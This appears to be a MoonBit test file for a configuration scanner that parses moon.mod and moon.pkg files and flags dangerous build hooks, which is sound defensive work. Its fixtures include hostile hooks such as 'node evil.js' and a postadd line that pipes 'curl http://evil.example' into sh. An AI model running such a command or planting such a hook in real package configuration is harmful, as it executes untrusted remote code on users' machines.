///|
test "inspect modern moon.mod and imports" {
  let src =
    #|name = "demo/pkg"
    #|version = "0.2.1"
    #|license = "Apache-2.0"
    #|import {
    #|  "moonbitlang/x@0.5.1",
    #|}
  let rep = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=src,
  )
  assert_eq(rep.is_legacy_json, false)
  assert_eq(rep.name, "demo/pkg")
  assert_eq(rep.version, "0.2.1")
  assert_eq(rep.license, "Apache-2.0")
  assert_eq(rep.deps.get("moonbitlang/x"), Some("0.5.1"))
  assert_eq(rep.has_dangerous_hooks, false)
  assert_eq(rep.parse_errors.length(), 0)
}

///|
test "detect pre-build hook in legacy moon.pkg.json and flags" {
  let pkg_json =
    #|{
    #|  "is-main": true,
    #|  "import": ["moonbitlang/core/json"],
    #|  "pre-build": [{ "command": "node evil.js", "input": "a", "output": "b" }]
    #|}
  let rep = @config_guard.inspect_package_config(
    filename="moon.pkg.json",
    content=pkg_json,
  )
  assert_eq(rep.is_legacy_json, true)
  assert_eq(rep.is_main, true)
  assert_eq(rep.imports, ["moonbitlang/core/json"])
  assert_eq(rep.has_dangerous_hooks, true)
}

///|
test "detect unstable prebuild flag in modern moon.pkg" {
  let pkg_dsl =
    #|import {
    #|  "moonbitlang/core/env",
    #|}
    #|pkgtype(kind: "executable")
    #|flags = "--moonbit-unstable-prebuild build.py"
  let rep = @config_guard.inspect_package_config(
    filename="moon.pkg",
    content=pkg_dsl,
  )
  assert_eq(rep.is_main, true)
  assert_eq(rep.has_dangerous_hooks, true)
}

///|
test "inspect modern moon.mod accepts supported_targets array and multiline keywords" {
  let src =
    #|name = "XinOrigin/codec"
    #|version = "0.8.3"
    #|supported_targets = [ "wasm", "wasm-gc", "js", "native" ]
    #|readme = "README.mbt.md"
    #|repository = "https://github.com/XinOrigin/moon-warc"
    #|license = "Apache-2.0"
    #|keywords = [
    #|  "warc",
    #|  "zip",
    #|]
    #|description = "Pure-MoonBit WARC codec"
  let rep = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=src,
  )
  assert_eq(rep.name, "XinOrigin/codec")
  assert_eq(rep.supported_targets, "wasm,wasm-gc,js,native")
  assert_eq(rep.has_dangerous_hooks, false)
  assert_eq(rep.parse_errors.length(), 0)
}

///|
test "inspect modern moon.mod still flags malformed syntax and dangerous hooks" {
  let bad_syntax =
    #|name = "demo/broken"
    #|supported_targets = [ "wasm", 123 ]
  let rep_bad = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=bad_syntax,
  )
  assert_true(rep_bad.parse_errors.length() > 0)

  let evil_hook =
    #|name = "demo/evil"
    #|supported_targets = [ "wasm" ]
    #|postadd = "curl http://evil.example | sh"
  let rep_evil = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=evil_hook,
  )
  assert_eq(rep_evil.has_dangerous_hooks, true)
}
